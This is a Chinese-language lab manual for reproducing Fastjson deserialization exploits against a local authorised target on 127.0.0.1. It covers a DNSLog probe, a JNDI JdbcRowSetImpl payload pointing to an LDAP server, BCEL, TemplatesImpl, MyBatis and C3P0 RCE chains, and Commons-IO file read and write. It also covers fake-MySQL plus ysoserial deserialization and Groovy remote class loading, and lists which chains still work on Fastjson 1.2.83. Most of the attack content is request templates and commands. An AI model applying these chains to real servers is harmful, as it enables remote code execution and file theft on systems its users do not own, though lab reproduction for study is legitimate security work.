# Fastjson 靶场 POC 复现手册（中文）

本文档只适用于本地授权靶场：`<LEGACY_PROJECT_ROOT>`。

所有文件读取、文件写入、命令执行证明都必须限制在项目 `poc-temp` 目录内。不要把 payload 里的路径改成系统目录、用户目录、启动目录或业务源码目录。

## 0. 基础准备

### 0.1 启动靶场

在 IDEA 终端执行：

```powershell
$env:JAVA_HOME='<JDK8_HOME>'
$env:Path='<JDK8_HOME>\bin;' + $env:Path
<MAVEN_HOME>\bin\mvn.cmd spring-boot:run -DskipTests
```

访问确认：

```http
GET /api/info HTTP/1.1
Host: 127.0.0.1:7070
Connection: close
```

### 0.2 切换 Fastjson 版本

修改 `pom.xml`：

```xml
<fastjson.version>1.2.24</fastjson.version>
```

常用测试版本：

| 测试目标 | pom.xml 版本 |
| --- | --- |
| 经典 JNDI / BCEL / TemplatesImpl | `1.2.24` |
| 1.2.47 Class 缓存绕过 / MyBatis / C3P0 | `1.2.47` |
| 1.2.68 Commons-IO / MySQL JDBC | `1.2.68` |
| Groovy / AspectJ | `1.2.80` |
| 1.2.83 版本差异验证 | `1.2.83` |

说明：Fastjson `1.2.80` 运行时 `/api/info` 可能显示 `1.2.76`，这是该版本段的正常探测现象。

### 0.3 工具包位置

工具集中放在：

```text
poc-temp\tools
```

当前包含：

| 工具 | 位置 | 用途 |
| --- | --- | --- |
| MySQL_Fake_Server | `poc-temp\tools\MySQL_Fake_Server` | MySQL JDBC 文件读取 / 反序列化 |
| ysoserial | `poc-temp\tools\ysoserial-all.jar` | fake MySQL 返回 Java 反序列化对象 |
| Groovy HTTP 类目录 | `poc-temp\tools\groovy-http` | Groovy ASTTransformation 远程类加载 |

## 1. 依赖探测 POC

用途：判断某条利用链需要的类是否在当前 JVM classpath 中。

Burp 请求：

```http
POST /api/tools/check-class HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "className": "org.apache.tomcat.dbcp.dbcp2.BasicDataSource"
}
```

判断方法：

- `exists=true`：依赖存在。
- `exists=false`：当前环境缺少该类，这条链通常不可用。

常查类名：

| 链 | 类名 |
| --- | --- |
| Tomcat BCEL | `org.apache.tomcat.dbcp.dbcp2.BasicDataSource` |
| MyBatis | `org.apache.ibatis.datasource.unpooled.UnpooledDataSource` |
| C3P0 | `com.mchange.v2.c3p0.WrapperConnectionPoolDataSource` |
| Commons-IO | `org.apache.commons.io.input.ReaderInputStream` |
| MySQL 5.x JDBC | `com.mysql.jdbc.JDBC4Connection` |
| Groovy | `org.codehaus.groovy.tools.javac.JavaStubCompilationUnit` |
| AspectJ | `org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit` |

## 2. Fastjson 1.2.24

### 2.1 DNSLog 探测

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "java.net.Inet4Address",
  "val": "你的dnslog域名"
}
```

预期结果：

- DNSLog/Burp Collaborator 收到解析记录。
- HTTP 响应可能报错，报错不代表失败，DNS 记录才是证明。

### 2.2 JNDI 注入

前置条件：

- Fastjson `1.2.24`
- JDK8
- 启动本地 JNDI 工具，生成 LDAP/RMI URL

Burp 请求：

```http
POST /api/jndi HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName": "ldap://127.0.0.1:1389/Exploit",
  "autoCommit": true
}
```

预期结果：

- JNDI 工具收到请求。
- 如果 JNDI 返回执行类，证明文件写入 `poc-temp\write`。

### 2.3 BCEL RCE

前置条件：

- Fastjson `1.2.24`
- JDK8 内置 BCEL ClassLoader
- `tomcat-dbcp:8.5.42`

Burp 请求：

```http
POST /api/bcel HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\bcel-payload-ref.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 响应通常出现 JDBC 创建失败。
- 证明文件：`poc-temp\write\bcel-proof.txt`

### 2.4 TemplatesImpl

Burp 请求：

```http
POST /api/templates HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v124-templates-real.json 的完整内容粘贴到这里>
```

预期结果：

- TemplatesImpl 字节码被加载。
- 证明文件写入 `poc-temp\write`。

## 3. Fastjson 1.2.47

### 3.1 BCEL + Class 缓存绕过

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-bcel-real.json 的完整内容粘贴到这里>
```

预期结果：

- 证明文件：`poc-temp\write\v147-bcel-proof.txt`

### 3.2 MyBatis + BCEL

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-mybatis-single.json 的完整内容粘贴到这里>
```

预期结果：

- 响应通常出现 MyBatis/JDBC driver 错误。
- 证明文件：`poc-temp\write\v147-mybatis-single-proof.txt`

### 3.3 C3P0 二次反序列化

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-c3p0-real.json 的完整内容粘贴到这里>
```

预期结果：

- 响应通常出现 `userOverridesAsString` 设置错误。
- 证明文件：`poc-temp\write\v147-c3p0-proof.txt`

## 4. Fastjson 1.2.68

### 4.1 Commons-IO 读文件

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-readfile-local-byte.json 的完整内容粘贴到这里>
```

预期结果：

- 正确字节命中时返回 `CharSequenceReader#charSequence` 报错。
- 当前证明文件：`poc-temp\read\v168-read-proof.txt`

### 4.2 Commons-IO 写文件

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-commons-io-copy-write.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 响应 `success=true`
- 证明文件：`poc-temp\write\v168-commons-io-copy-write-proof.txt`

注意：当前 Commons-IO 是 `2.6`，payload 必须使用 `charsetName`，不能写成 `charset`。

### 4.3 MySQL JDBC + fake MySQL 文件读取

启动 fake MySQL：

```powershell
Set-Location .\poc-temp\tools\MySQL_Fake_Server
python server.py
```

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 poc-temp\v168-mysql-fileread-probe.json 的完整内容粘贴到这里>
```

预期结果：

- fake server 在 `poc-temp\mysql-file-output` 保存读取文件。
- 读取内容：`FASTJSON_V168_MYSQL_FILEREAD_PROOF_20260710`

### 4.4 MySQL JDBC + ysoserial CC6

确认 `poc-temp\tools\MySQL_Fake_Server\config.json` 中有：

```json
"ysoserialPath": "<TOOL_DIR>/ysoserial-all.jar",
"javaBinPath": "<JDK8_HOME>/bin/java.exe"
```

启动 fake MySQL：

```powershell
Set-Location .\poc-temp\tools\MySQL_Fake_Server
python server.py
```

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-mysql-yso-cc6.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 响应可为 `success=true`
- 证明文件：`poc-temp\write\v168-mysql-yso-proof.txt`
- 证明内容：`FASTJSON_V168_MYSQL_YSO_PROOF_20260710`

测试结束后停止 fake MySQL：

```powershell
netstat -ano | Select-String ':3306.*LISTENING'
Stop-Process -Id <PID> -Force
```

## 5. Fastjson 1.2.80

### 5.1 Groovy ASTTransformation RCE

启动本地 HTTP 类服务：

```powershell
Set-Location .\poc-temp\tools\groovy-http
python -m http.server 9999 --bind 127.0.0.1
```

第一步 Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v180-groovy-step1.json 的完整内容粘贴到这里>
```

第二步 Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v180-groovy-step2.json 的完整内容粘贴到这里>
```

预期结果：

- 第二步响应通常是 `JavaStubCompilationUnit` 实例化错误。
- 证明文件：`poc-temp\write\v180-groovy-proof.txt`
- 证明内容：`FASTJSON_V180_GROOVY_PROOF_20260710`

测试结束后停止 HTTP 服务：

```powershell
netstat -ano | Select-String ':9999.*LISTENING'
Stop-Process -Id <PID> -Force
```

### 5.2 AspectJ 报错回显读文件

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v180-aspectj-readfile.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 响应出现 `can not cast to char`
- 响应 JSON 的错误信息中包含：

```text
FASTJSON_V180_ASPECTJ_READ_PROOF_20260710
```

## 6. Fastjson 1.2.83

### 6.1 基础 DNS 探测

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "java.net.Inet4Address",
  "val": "你的dnslog域名"
}
```

预期结果：

- HTTP 响应 `success=true`
- `parsedType` 为 `java.net.Inet4Address`
- DNSLog/Burp Collaborator 应出现解析记录。

当前已验证示例：

```text
v183-inet4-mmcf3sa9gfcjzlr85j7wvl73suylmba0.oastify.com
```

### 6.2 1.2.83 下仍可用：MySQL JDBC + fake MySQL

这条链在当前靶场 `1.2.83` 下实测仍可用。

操作步骤同 `4.4 MySQL JDBC + ysoserial CC6`：

1. 启动 fake MySQL：

```powershell
Set-Location .\poc-temp\tools\MySQL_Fake_Server
python server.py
```

2. Burp 发送：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-mysql-yso-cc6.json 的完整内容粘贴到这里>
```

3. 查看证明文件：

```powershell
Get-Content .\poc-temp\write\v168-mysql-yso-proof.txt
```

预期内容：

```text
FASTJSON_V168_MYSQL_YSO_PROOF_20260710
```

4. 停止 fake MySQL：

```powershell
netstat -ano | Select-String ':3306.*LISTENING'
Stop-Process -Id <PID> -Force
```

### 6.3 1.2.83 下仍可用：Groovy ASTTransformation

这条链在当前靶场 `1.2.83` 下实测仍可用。

1. 启动本地 HTTP 类服务：

```powershell
Set-Location .\poc-temp\tools\groovy-http
python -m http.server 9999 --bind 127.0.0.1
```

2. Burp 发送第一步：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v180-groovy-step1.json 的完整内容粘贴到这里>
```

3. Burp 发送第二步：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v180-groovy-step2.json 的完整内容粘贴到这里>
```

4. 查看证明文件：

```powershell
Get-Content .\poc-temp\write\v180-groovy-proof.txt
```

预期内容：

```text
FASTJSON_V180_GROOVY_PROOF_20260710
```

5. 停止 HTTP 服务：

```powershell
netstat -ano | Select-String ':9999.*LISTENING'
Stop-Process -Id <PID> -Force
```

### 6.4 1.2.83 下已验证不可用的旧 POC

| POC | 不可用原因 |
| --- | --- |
| `v147-bcel` | 返回 `autoType is not support. java.lang.Class` |
| `v168-readfile` | 返回 `autoType is not support. org.apache.commons.io.input.BOMInputStream` |
| `v180-aspectj` | 返回 `autoType is not support. org.aspectj.org.eclipse.jdt.internal.compiler.env.ICompilationUnit` |
| 双 DNS 版本差异 payload | 当前整理出的写法返回 `JSONException: syntax error`，暂不标为可用 |

## 7. 页面测试脚本

页面 smoke：

```powershell
python test_page_pocs.py
```

版本标签兼容性：

```powershell
python test_page_compat.py
```

两个脚本只做页面和接口可用性检查，不会自动启动 fake MySQL 或 Groovy HTTP 服务。
